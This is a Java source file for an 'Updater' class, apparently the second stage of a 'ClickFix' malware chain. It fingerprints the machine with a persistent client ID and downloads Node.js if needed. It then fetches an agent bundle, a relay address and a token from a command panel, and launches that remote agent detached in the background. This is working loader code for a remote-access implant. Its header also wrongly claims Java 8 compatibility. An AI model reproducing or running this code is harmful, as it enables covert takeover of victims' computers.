import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.time.Duration;
import java.time.LocalDateTime;
import java.util.Base64;
import java.util.UUID;

/**
 * RDK bootstrap for the ClickFix chain (Loader.jar -> Updater.jar).
 *
 * On a fresh machine this installs everything the RDK stack needs:
 *   1. clientId (existing state/client.id is reused when present)
 *   2. Node.js (only when missing: PATH, Program Files, install home)
 *   3. the self-contained @rdk agent bundle from the panel (/rdk-agent.zip)
 *   4. relay URL + token via /api/v1/clients/{id}/rdk-config
 *   5. starts `node run.mjs` detached (logs into state/updater-node.log)
 *
 * Java 8+ compatible, stdlib only. arg[0] optionally overrides the panel URL.
 */
public class Updater {

    private static final String PANEL_URL = "http://127.0.0.1:9090";
    private static final String NODE_DIST_URL =
            "https://nodejs.org/dist/v22.14.0/node-v22.14.0-win-x64.zip";
    private static final int HTTP_1_1 = 1;

    public static void main(String[] args) {
        String panel = (args.length > 0 && !args[0].isBlank())
                ? args[0].replaceAll("/+$", "")
                : PANEL_URL.replaceAll("/+$", "");
        Path home = installHome();
        log(home, "updater start, panel=" + panel + " home=" + home);
        try {
            String clientId = ensureClientId(home);
            RdkConfig cfg = fetchRdkConfig(panel, clientId, home);
            if (cfg == null) {
                log(home, "rdk-config unavailable; falling back to relay from panel host");
                cfg = new RdkConfig(panel.replaceFirst("^(https?://[^:/]+)(?::\\d+)?$", "$1:8091"), "");
            }
            Path node = ensureNode(home);
            Path rdkDir = home.resolve("rdk");
            ensureBundle(panel, rdkDir);
            launch(node, rdkDir, clientId, cfg, home);
            log(home, "done: agent launched clientId=" + clientId + " relay=" + cfg.relayUrl);
        } catch (Exception e) {
            log(home, "FATAL " + e);
        }
    }

    // ---------------- install home / identity ----------------

    private static Path installHome() {
        String prop = System.getProperty("jbootstrap.home", "").trim();
        if (!prop.isEmpty()) {
            return Path.of(prop);
        }
        String local = System.getenv("LOCALAPPDATA");
        return Path.of(local == null ? "." : local, "jbootstrap");
    }

    private static String ensureClientId(Path home) throws IOException {
        Path idFile = home.resolve("state").resolve("client.id");
        if (Files.isRegularFile(idFile)) {
            String id = Files.readString(idFile, StandardCharsets.UTF_8).trim();
            if (!id.isBlank()) {
                return id;
            }
        }
        String id = UUID.randomUUID().toString();
        Files.createDirectories(idFile.getParent());
        Files.writeString(idFile, id, StandardCharsets.UTF_8);
        return id;
    }

    // ---------------- relay config ----------------

    private record RdkConfig(String relayUrl, String token) {}

    private static RdkConfig fetchRdkConfig(String panel, String clientId, Path home) {
        String url = panel + "/api/v1/clients/" + clientId + "/rdk-config";
        for (int attempt = 1; attempt <= 3; attempt++) {
            try {
                HttpClient client = HttpClient.newBuilder()
                        .version(HttpClient.Version.HTTP_1_1)
                        .connectTimeout(Duration.ofSeconds(4))
                        .build();
                HttpRequest req = HttpRequest.newBuilder(URI.create(url))
                        .timeout(Duration.ofSeconds(8))
                        .GET()
                        .build();
                HttpResponse<String> resp = client.send(req, HttpResponse.BodyHandlers.ofString());
                if (resp.statusCode() == 200) {
                    String body = resp.body();
                    String relay = jsonField(body, "relayUrl");
                    String token = jsonField(body, "token");
                    if (relay != null && !relay.isBlank()) {
                        return new RdkConfig(relay, token == null ? "" : token);
                    }
                }
            } catch (Exception e) {
                log(home, "rdk-config attempt " + attempt + ": " + e.getMessage());
            }
            try {
                Thread.sleep(1500);
            } catch (InterruptedException e) {
                Thread.currentThread().interrupt();
                break;
            }
        }
        return null;
    }

    private static String jsonField(String json, String key) {
        String needle = "\"" + key + "\":\"";
        int i = json.indexOf(needle);
        if (i < 0) {
            return null;
        }
        int start = i + needle.length();
        int end = json.indexOf('"', start);
        return end > start ? json.substring(start, end) : null;
    }

    // ---------------- Node.js ----------------

    private static Path ensureNode(Path home) throws Exception {
        String fromEnv = System.getenv("JB_NODE");
        if (fromEnv != null && !fromEnv.isBlank() && Files.isRegularFile(Path.of(fromEnv))) {
            return Path.of(fromEnv);
        }
        for (String name : new String[] {"node.exe", "node"}) {
            String path = System.getenv("PATH");
            if (path != null) {
                for (String part : path.split(";")) {
                    if (!part.isBlank()) {
                        Path cand = Path.of(part.trim(), name);
                        if (Files.isRegularFile(cand)) {
                            return cand;
                        }
                    }
                }
            }
        }
        String[] fixed = {
            "C:\\Program Files\\nodejs\\node.exe",
            home.resolve("node").resolve("node.exe").toString(),
            System.getenv("LOCALAPPDATA") + "\\Programs\\nodejs\\node.exe",
        };
        for (String cand : fixed) {
            if (Files.isRegularFile(Path.of(cand))) {
                return Path.of(cand);
            }
        }
        // Download and unpack Node into the install home (bsdtar is on Win10+).
        log(home, "node not found, downloading " + NODE_DIST_URL);
        Path zip = home.resolve("node-dist.zip");
        download(NODE_DIST_URL, zip);
        Path nodeDir = home.resolve("node");
        Files.createDirectories(nodeDir);
        run(home, "tar", "-xf", zip.toString(), "-C", nodeDir.toString());
        Files.deleteIfExists(zip);
        Path exe = nodeDir.resolve("node-v22.14.0-win-x64").resolve("node.exe");
        if (!Files.isRegularFile(exe)) {
            throw new IOException("node.exe missing after unpack at " + exe);
        }
        return exe;
    }

    // ---------------- rdk bundle ----------------

    private static void ensureBundle(String panel, Path rdkDir) throws Exception {
        // Reuse an existing self-contained bundle if present and working.
        if (Files.isRegularFile(rdkDir.resolve("run.mjs"))
                && Files.isDirectory(rdkDir.resolve("node_modules").resolve("@rdk").resolve("agent-bridge"))) {
            log(rdkDir.getParent(), "rdk bundle already present, reusing");
            return;
        }
        Path zip = rdkDir.getParent().resolve("rdk-agent.zip");
        download(panel + "/rdk-agent.zip", zip);
        Files.createDirectories(rdkDir);
        run(rdkDir.getParent(), "tar", "-xf", zip.toString(), "-C", rdkDir.toString());
        Files.deleteIfExists(zip);
        if (!Files.isRegularFile(rdkDir.resolve("run.mjs"))) {
            throw new IOException("run.mjs missing after bundle unpack");
        }
    }

    // ---------------- launch ----------------

    private static void launch(Path node, Path rdkDir, String clientId, RdkConfig cfg, Path home)
            throws Exception {
        Files.createDirectories(home.resolve("state"));
        ProcessBuilder pb = new ProcessBuilder(
                node.toString(),
                rdkDir.resolve("run.mjs").toAbsolutePath().normalize().toString(),
                "--clientId", clientId,
                "--relay", cfg.relayUrl);
        if (cfg.token != null && !cfg.token.isBlank()) {
            pb.command().add("--token");
            pb.command().add(cfg.token);
        }
        pb.directory(rdkDir.toFile());
        pb.redirectErrorStream(true);
        pb.redirectOutput(home.resolve("state").resolve("updater-node.log").toFile());
        pb.start();
        log(home, "node started pid=" + pb.toString());
    }

    // ---------------- small utils ----------------

    private static void download(String url, Path dst) throws IOException {
        HttpClient client = HttpClient.newBuilder()
                .version(HttpClient.Version.HTTP_1_1)
                .connectTimeout(Duration.ofSeconds(10))
                .followRedirects(HttpClient.Redirect.NORMAL)
                .build();
        HttpRequest req = HttpRequest.newBuilder(URI.create(url))
                .timeout(Duration.ofSeconds(120))
                .GET()
                .build();
        try {
            HttpResponse<InputStream> resp = client.send(req, HttpResponse.BodyHandlers.ofInputStream());
            if (resp.statusCode() != 200) {
                throw new IOException("HTTP " + resp.statusCode() + " for " + url);
            }
            try (InputStream in = resp.body()) {
                Files.createDirectories(dst.getParent());
                Files.copy(in, dst, java.nio.file.StandardCopyOption.REPLACE_EXISTING);
            }
        } catch (InterruptedException e) {
            Thread.currentThread().interrupt();
            throw new IOException("interrupted downloading " + url, e);
        }
    }

    private static void run(Path cwd, String... cmd) throws Exception {
        ProcessBuilder pb = new ProcessBuilder(cmd);
        pb.directory(cwd.toFile());
        pb.redirectErrorStream(true);
        Process p = pb.start();
        int code = p.waitFor();
        if (code != 0) {
            throw new IOException("command failed (" + code + "): " + String.join(" ", cmd));
        }
    }

    private static void log(Path home, String line) {
        try {
            Path state = home.resolve("state");
            Files.createDirectories(state);
            try (var w = Files.newBufferedWriter(state.resolve("updater.log"),
                    StandardCharsets.UTF_8,
                    java.nio.file.StandardOpenOption.CREATE,
                    java.nio.file.StandardOpenOption.APPEND)) {
                w.write(LocalDateTime.now() + "  " + line + "\n");
            }
        } catch (Exception ignored) {
        }
    }
}
